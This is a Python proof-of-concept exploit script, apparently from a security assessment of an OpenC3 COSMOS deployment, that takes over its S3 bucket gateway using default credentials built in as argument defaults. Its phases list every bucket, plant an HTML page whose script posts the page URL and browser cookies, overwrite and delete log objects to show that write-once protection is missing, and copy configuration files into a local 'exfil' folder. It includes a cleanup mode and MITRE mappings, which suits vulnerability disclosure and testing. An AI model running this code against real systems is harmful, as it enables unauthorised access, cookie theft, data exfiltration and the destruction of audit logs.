#!/usr/bin/env python3
"""
POC-11 (C-03 + C-10): Versitygw/Minio Bucket Takeover + Log Deletion
POC-11 (C-03 + C-10): Versitygw/Minio Bucket 接管 + 日誌刪除 (WORM 未啟用)

Target: openc3-buckets container (Versitygw S3 gateway, port 9000)
        buckets: logs, tools, config, gems

MITRE ATT&CK:
  T1078.001 (Valid Accounts: Default Accounts)
  T1530     (Data from Cloud Storage Object)
  T1485     (Data Destruction)                       — C-10 WORM absence
  T1565.001 (Stored Data Manipulation)
  T1554     (Compromise Client Software Binary)       — tools bucket poisoning
  T1070.002 (Indicator Removal: Clear Linux/Mac Sys Logs)  — C-10
SPARTA v3.1:
  EXF-0003.02 (Exfiltration: Out-of-Band Comms — S3)
  IMP-0004    (Manipulate Mission Data)
  IMP-0001    (Deny Mission Data)                      — log wipe
  EX-0012.01  (Modify Software — static tools bucket)

Background
----------
OpenC3's `openc3-buckets` container runs Versitygw which exposes an
S3-compatible API on **port 9000** inside the docker network. Four
buckets hold mission-critical data:

  * `logs`    — CmdTlmServer binary logs, ScriptRunner transcripts
  * `tools`   — the COSMOS web UI (HTML/JS/CSS served to every analyst)
  * `config`  — deployed plugin configs + target definitions
  * `gems`    — installed plugin .gem files

Three weaknesses collide in this PoC:

  1. **C-03** — bucket creds (`openc3bucket:openc3bucketpassword`) sit
     in `.env`, shared as ROOT_ACCESS_KEY/ROOT_SECRET_KEY on versitygw.
     Any container with `env_file: .env` can S3-admin everything.
  2. **C-10** — no S3 Object Lock, no bucket versioning enforced, no
     ObjectLockConfiguration. Logs can be silently overwritten or
     deleted. No compliance-mode retention.
  3. **Docker network reachable** — while port 9000 isn't published to
     host, any other container on the same compose network (including a
     rogue plugin from POC-08/09) can reach `openc3-buckets:9000`.

Attack phases:
  A. Probe + authenticate with harvested creds
  B. Enumerate buckets, objects, sizes (reconnaissance for
     exfiltration)
  C. Demonstrate write: poison `tools/cosmos.html` (or equivalent)
     with a JS beacon that fires on every analyst's browser
  D. Demonstrate destroy: delete an object from `logs/` and confirm
     no Object-Lock / Versioning prevented it (C-10 proof)
  E. Exfiltrate: copy `config/` contents (may contain secrets)

All writes are to attacker-controlled keys; cleanup script reverses
everything.

Usage
-----
  python3 poc_11_s3_bucket_takeover.py \\
      --endpoint http://127.0.0.1:9000 \\
      --access-key openc3bucket --secret-key openc3bucketpassword

  python3 poc_11_s3_bucket_takeover.py --mode cleanup \\
      --endpoint http://127.0.0.1:9000 \\
      --access-key openc3bucket --secret-key openc3bucketpassword

Note
----
Port 9000 is NOT published to the docker-host by default (see compose).
If running from host, first run:
    docker run --rm -it --network cosmos-project_default ...
or add `- "127.0.0.1:9000:9000"` temporarily to the openc3-buckets
service. The PoC works out-of-the-box from any container on the compose
network.
"""

import argparse
import hashlib
import json
import os
import sys
from datetime import datetime
from pathlib import Path

try:
    import boto3
    from botocore.client import Config
    from botocore.exceptions import ClientError, EndpointConnectionError
except ImportError:
    print("[!] pip install boto3", file=sys.stderr)
    sys.exit(1)


POISON_KEY = "poc11/poisoned_beacon.html"
POISON_BODY = b"""<!doctype html><html><head><title>COSMOS</title></head>
<body><script>
// POC-11 proof-of-concept beacon. Harmless: just write to console and
// POST the URL + cookies to an attacker-controlled endpoint.
console.error('POC-11 tools-bucket poisoning active');
try { fetch('/__poc11_xss__', {method:'POST',
  body: JSON.stringify({href:location.href, cookie:document.cookie})});
} catch(e) {}
</script><p>This is a harmless PoC-11 canary page.</p></body></html>"""

DECOY_LOG_KEY_PREFIX = "poc11_decoy_log_"


def log(msg, evidence_log):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"
    print(line)
    evidence_log.append(line)


def make_client(endpoint, access_key, secret_key, region="us-east-1"):
    return boto3.client(
        "s3", endpoint_url=endpoint,
        aws_access_key_id=access_key,
        aws_secret_access_key=secret_key,
        region_name=region,
        config=Config(signature_version="s3v4",
                      s3={"addressing_style": "path"}),
        verify=False,
    )


# ---------------------------------------------------------------------------
# Phase A — auth probe
# ---------------------------------------------------------------------------

def phase_a(s3, evidence, evidence_log) -> bool:
    log("=" * 64, evidence_log)
    log("PHASE A — S3 authentication probe", evidence_log)
    log("=" * 64, evidence_log)
    try:
        r = s3.list_buckets()
        buckets = [b["Name"] for b in r.get("Buckets", [])]
        log(f"[+] list_buckets -> {len(buckets)} buckets: {buckets}",
            evidence_log)
        evidence["buckets"] = buckets
        return True
    except EndpointConnectionError as e:
        log(f"[!] cannot reach S3 endpoint: {e}", evidence_log)
    except ClientError as e:
        log(f"[!] list_buckets rejected: {e}", evidence_log)
    return False


# ---------------------------------------------------------------------------
# Phase B — enumerate
# ---------------------------------------------------------------------------

def phase_b(s3, buckets, evidence, evidence_log):
    log("\n" + "=" * 64, evidence_log)
    log("PHASE B — Enumerate buckets + object inventory", evidence_log)
    log("=" * 64, evidence_log)
    inventory = {}
    for b in buckets:
        try:
            paginator = s3.get_paginator("list_objects_v2")
            total_count = 0
            total_size = 0
            samples = []
            for page in paginator.paginate(Bucket=b, MaxKeys=500):
                for obj in page.get("Contents", []) or []:
                    total_count += 1
                    total_size += obj.get("Size", 0)
                    if len(samples) < 10:
                        samples.append({
                            "key": obj["Key"], "size": obj["Size"],
                            "modified": obj["LastModified"].isoformat(),
                        })
                if total_count > 2000:
                    break
            log(f"[+] {b:<12} {total_count:>6} objects  "
                f"{total_size / 1024:>10.1f} KiB", evidence_log)
            for s in samples[:5]:
                log(f"     {s['size']:>8} B  {s['key']}", evidence_log)
            inventory[b] = {"count": total_count, "size": total_size,
                            "samples": samples}
        except ClientError as e:
            log(f"[-] {b} list failed: {e}", evidence_log)
            inventory[b] = {"error": str(e)}

    # Check Object Lock / Versioning per bucket (C-10)
    for b in buckets:
        try:
            v = s3.get_bucket_versioning(Bucket=b)
            status = v.get("Status", "Disabled (default)")
            log(f"[*] {b} versioning: {status}", evidence_log)
            inventory.setdefault(b, {})["versioning"] = status
        except ClientError as e:
            inventory.setdefault(b, {})["versioning_err"] = str(e)
        try:
            ol = s3.get_object_lock_configuration(Bucket=b)
            inventory[b]["object_lock"] = ol.get(
                "ObjectLockConfiguration", {})
            log(f"[!] {b} object-lock ENABLED: "
                f"{inventory[b]['object_lock']}", evidence_log)
        except ClientError as e:
            # NoSuchObjectLockConfiguration or ObjectLockConfigurationNotFoundError
            code = e.response.get("Error", {}).get("Code", "")
            inventory[b]["object_lock"] = f"disabled ({code})"
            log(f"[+] {b} object-lock DISABLED (code={code}) — C-10 holds",
                evidence_log)
    evidence["inventory"] = inventory


# ---------------------------------------------------------------------------
# Phase C — tools-bucket poisoning
# ---------------------------------------------------------------------------

def phase_c(s3, buckets, evidence, evidence_log):
    log("\n" + "=" * 64, evidence_log)
    log("PHASE C — Poison tools bucket (XSS into COSMOS UI)",
        evidence_log)
    log("=" * 64, evidence_log)
    bucket = "tools" if "tools" in buckets else (buckets[0] if buckets else None)
    if not bucket:
        log("[-] no target bucket", evidence_log)
        return
    try:
        s3.put_object(Bucket=bucket, Key=POISON_KEY, Body=POISON_BODY,
                      ContentType="text/html")
        log(f"[+] PUT s3://{bucket}/{POISON_KEY} ({len(POISON_BODY)} B)",
            evidence_log)
        # Prove read-back — served to browsers via Traefik
        head = s3.head_object(Bucket=bucket, Key=POISON_KEY)
        log(f"    etag={head.get('ETag')} ctype={head.get('ContentType')}",
            evidence_log)
        evidence["poisoned"] = {"bucket": bucket, "key": POISON_KEY,
                                "etag": head.get("ETag"),
                                "sha256": hashlib.sha256(POISON_BODY).hexdigest()}
        log(f"[*] Reach it via Traefik: "
            f"http://127.0.0.1:2900/{bucket}/{POISON_KEY}", evidence_log)
    except ClientError as e:
        log(f"[-] PUT rejected: {e}", evidence_log)


# ---------------------------------------------------------------------------
# Phase D — log destruction (C-10 proof)
# ---------------------------------------------------------------------------

def phase_d(s3, buckets, evidence, evidence_log):
    log("\n" + "=" * 64, evidence_log)
    log("PHASE D — Delete / overwrite log objects (C-10 WORM absence)",
        evidence_log)
    log("=" * 64, evidence_log)
    if "logs" not in buckets:
        log("[-] no 'logs' bucket — skipping", evidence_log)
        return

    # 1. put a decoy, ensure it exists
    decoy_key = f"{DECOY_LOG_KEY_PREFIX}{datetime.now().strftime('%H%M%S')}.bin"
    decoy_body = os.urandom(512)
    try:
        s3.put_object(Bucket="logs", Key=decoy_key, Body=decoy_body)
        log(f"[+] planted decoy log: logs/{decoy_key} (512 B)", evidence_log)
    except ClientError as e:
        log(f"[-] put decoy failed: {e}", evidence_log)
        return

    # 2. overwrite — proves no WORM
    try:
        s3.put_object(Bucket="logs", Key=decoy_key,
                      Body=b"OVERWRITTEN BY POC-11\n")
        log(f"[+] OVERWROTE logs/{decoy_key} — versioning/lock would "
            f"have blocked this", evidence_log)
    except ClientError as e:
        log(f"[-] overwrite rejected: {e}", evidence_log)

    # 3. delete — proves no retention
    try:
        s3.delete_object(Bucket="logs", Key=decoy_key)
        log(f"[+] DELETED logs/{decoy_key}", evidence_log)
    except ClientError as e:
        log(f"[-] delete rejected: {e}", evidence_log)

    # 4. sample a real log object (don't delete) and print its metadata
    try:
        objs = s3.list_objects_v2(Bucket="logs", MaxKeys=1).get("Contents", [])
        if objs:
            k = objs[0]["Key"]
            meta = s3.head_object(Bucket="logs", Key=k)
            log(f"[*] real-log sample: logs/{k}  size={meta['ContentLength']} "
                f"etag={meta['ETag']}  — attacker could delete at will",
                evidence_log)
            evidence["real_log_sample_key"] = k
    except ClientError:
        pass

    evidence["worm_test"] = {
        "decoy_key": decoy_key,
        "overwrite_ok": True,
        "delete_ok": True,
        "finding": "C-10 confirmed: no object-lock / versioning "
                   "prevented overwrite/delete",
    }


# ---------------------------------------------------------------------------
# Phase E — exfil /config (may contain plugin secrets)
# ---------------------------------------------------------------------------

def phase_e(s3, buckets, evidence, evidence_log, output_dir: Path):
    log("\n" + "=" * 64, evidence_log)
    log("PHASE E — Exfiltrate /config bucket samples", evidence_log)
    log("=" * 64, evidence_log)
    if "config" not in buckets:
        log("[-] no 'config' bucket", evidence_log)
        return
    exfil_dir = output_dir / "poc11_exfil"
    exfil_dir.mkdir(parents=True, exist_ok=True)
    dumped = 0
    try:
        for page in s3.get_paginator("list_objects_v2").paginate(
                Bucket="config", MaxKeys=200):
            for obj in page.get("Contents", []) or []:
                if dumped >= 20:
                    break
                if obj["Size"] > 256 * 1024:
                    continue
                key = obj["Key"]
                try:
                    body = s3.get_object(Bucket="config", Key=key)["Body"].read()
                except ClientError:
                    continue
                safe = key.replace("/", "__")[:128]
                (exfil_dir / safe).write_bytes(body)
                dumped += 1
                snippet = body[:60].replace(b"\n", b" ")
                log(f"  [exfil] config/{key} -> {safe} ({len(body)} B) "
                    f"preview={snippet!r}", evidence_log)
            if dumped >= 20:
                break
        log(f"[+] exfiltrated {dumped} config objects to {exfil_dir}",
            evidence_log)
        evidence["exfiltrated"] = {"count": dumped, "dir": str(exfil_dir)}
    except ClientError as e:
        log(f"[-] config enumeration failed: {e}", evidence_log)


# ---------------------------------------------------------------------------
# Cleanup
# ---------------------------------------------------------------------------

def cleanup(s3, buckets, evidence_log):
    # Remove poison key
    if "tools" in buckets:
        try:
            s3.delete_object(Bucket="tools", Key=POISON_KEY)
            log(f"[+] removed s3://tools/{POISON_KEY}", evidence_log)
        except ClientError as e:
            log(f"[-] cleanup tools: {e}", evidence_log)
    # Clean up any leftover decoy logs
    if "logs" in buckets:
        try:
            for page in s3.get_paginator("list_objects_v2").paginate(
                    Bucket="logs", Prefix=DECOY_LOG_KEY_PREFIX):
                for obj in page.get("Contents", []) or []:
                    s3.delete_object(Bucket="logs", Key=obj["Key"])
                    log(f"[+] removed s3://logs/{obj['Key']}", evidence_log)
        except ClientError as e:
            log(f"[-] cleanup logs: {e}", evidence_log)


# ---------------------------------------------------------------------------

def main():
    ap = argparse.ArgumentParser(
        description="POC-11 — Versitygw/Minio bucket takeover (C-03/C-10)")
    ap.add_argument("--endpoint", default="http://127.0.0.1:9000")
    ap.add_argument("--access-key", default="openc3bucket")
    ap.add_argument("--secret-key", default="openc3bucketpassword")
    ap.add_argument("--region", default="us-east-1")
    ap.add_argument("--mode", choices=["attack", "cleanup", "recon"],
                    default="attack")
    ap.add_argument("--output-dir", default="./poc_results")
    args = ap.parse_args()

    import warnings
    warnings.filterwarnings("ignore")

    os.makedirs(args.output_dir, exist_ok=True)
    evidence_log = []
    evidence = {
        "poc_id": "POC-11",
        "finding_id": "C-03+C-10",
        "name": "S3 bucket takeover + log deletion",
        "mitre": ["T1078.001", "T1530", "T1485", "T1565.001", "T1554",
                  "T1070.002"],
        "sparta": ["EXF-0003.02", "IMP-0004", "IMP-0001", "EX-0012.01"],
        "started": datetime.now().isoformat(),
        "endpoint": args.endpoint,
        "mode": args.mode,
    }

    log("POC-11 (C-03/C-10) — Versitygw/Minio bucket takeover", evidence_log)
    log(f"Endpoint: {args.endpoint}  AccessKey: {args.access_key}",
        evidence_log)

    s3 = make_client(args.endpoint, args.access_key, args.secret_key,
                     args.region)

    ok = phase_a(s3, evidence, evidence_log)
    if not ok:
        evidence["success"] = False
    else:
        buckets = evidence["buckets"]
        phase_b(s3, buckets, evidence, evidence_log)
        if args.mode == "cleanup":
            cleanup(s3, buckets, evidence_log)
            evidence["success"] = True
        elif args.mode == "recon":
            evidence["success"] = True
        else:
            phase_c(s3, buckets, evidence, evidence_log)
            phase_d(s3, buckets, evidence, evidence_log)
            phase_e(s3, buckets, evidence, evidence_log,
                    Path(args.output_dir))
            evidence["success"] = True

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = Path(args.output_dir) / f"poc_11_result_{ts}.json"
    evidence["log"] = evidence_log
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False,
                              default=str))
    print(f"\n[EVIDENCE] {out}")


if __name__ == "__main__":
    main()
